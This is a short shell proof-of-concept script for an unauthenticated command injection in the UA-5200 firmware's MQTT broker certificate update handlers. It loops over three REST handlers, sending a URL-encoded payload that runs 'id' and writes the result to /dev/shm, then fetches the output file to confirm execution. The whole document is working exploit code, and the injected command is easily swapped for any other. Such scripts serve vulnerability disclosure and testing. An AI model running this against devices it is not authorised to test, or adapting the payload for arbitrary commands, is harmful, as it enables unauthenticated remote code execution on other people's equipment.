#!/bin/sh
# UA-5200 1.4.6.0 - unauthenticated command injection in the MQTT broker certificate update handlers.
# The injected command is benign: it writes the output of id to a temporary file.
#
# usage: sh poc.sh <host> [port]
set -e

HOST="${1:?usage: sh poc.sh <host> [port]}"
PORT="${2:-80}"
BASE="http://${HOST}:${PORT}"
INJ='%3Bid%3E%2Fdev%2Fshm%2Fua5200_mqtt_proof%3B%23'

for H in UpdateMqttBrokerCACertificate UpdateMqttBrokerCertificate UpdateMqttBrokerPrivateKey; do
  echo "[$H]"
  curl -s -m 10 -w '\n    HTTP %{http_code}\n' \
    "$BASE/CGI?RestApi=${H}&ParameterArray=${INJ}"
done

echo "[proof]"
curl -s -m 10 "$BASE/DownloadFile/ua5200_mqtt_proof"
echo
